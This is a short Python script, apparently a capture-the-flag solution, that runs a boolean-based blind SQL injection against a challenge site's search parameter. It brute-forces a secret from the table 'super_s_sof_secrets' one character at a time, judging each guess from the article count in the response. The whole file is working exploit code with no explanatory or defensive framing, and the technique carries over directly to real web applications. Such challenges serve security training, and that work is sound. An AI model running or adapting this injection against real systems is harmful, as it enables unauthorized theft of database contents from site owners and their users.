import requests
import re
import string
import urllib.parse
import time

URL = "http://ssof2526.challenges.cwte.me:25262/?search="

CHARSET = (
    string.ascii_lowercase +
    string.ascii_uppercase +
    string.digits +
    "_{}-:!@#$%^&*()+=.,/ "
)

TABLE = "super_s_sof_secrets"
COLUMN = "secret"
COUNT_RE = re.compile(r"(\d+)\s+articles", re.IGNORECASE)

def is_true(payload):
    encoded = urllib.parse.quote(payload, safe='')
    full_url = URL + encoded
    r = requests.get(full_url)
    m = COUNT_RE.search(r.text)
    return m and int(m.group(1)) > 0

def extract_secret_row(row_offset):
    secret_value = ""
    for pos in range(1, 200):
        found = False
        for c in CHARSET:
            payload = (
                "%' AND substr((SELECT {} FROM {} LIMIT 1 OFFSET {}),{},1)='{}' --"
                .format(COLUMN, TABLE, row_offset, pos, c)
            )
            if is_true(payload):
                secret_value += c
                print(f"[+] pos={pos} -> {secret_value}")
                found = True
                break
        if not found:
            print(f"[✓] End of secret at position {pos}")
            break
    return secret_value

print("\n=== Extracting secret from row 0 ===")
flag = extract_secret_row(0)
print("\n==== FINAL SECRET / FLAG ====")
print(flag)
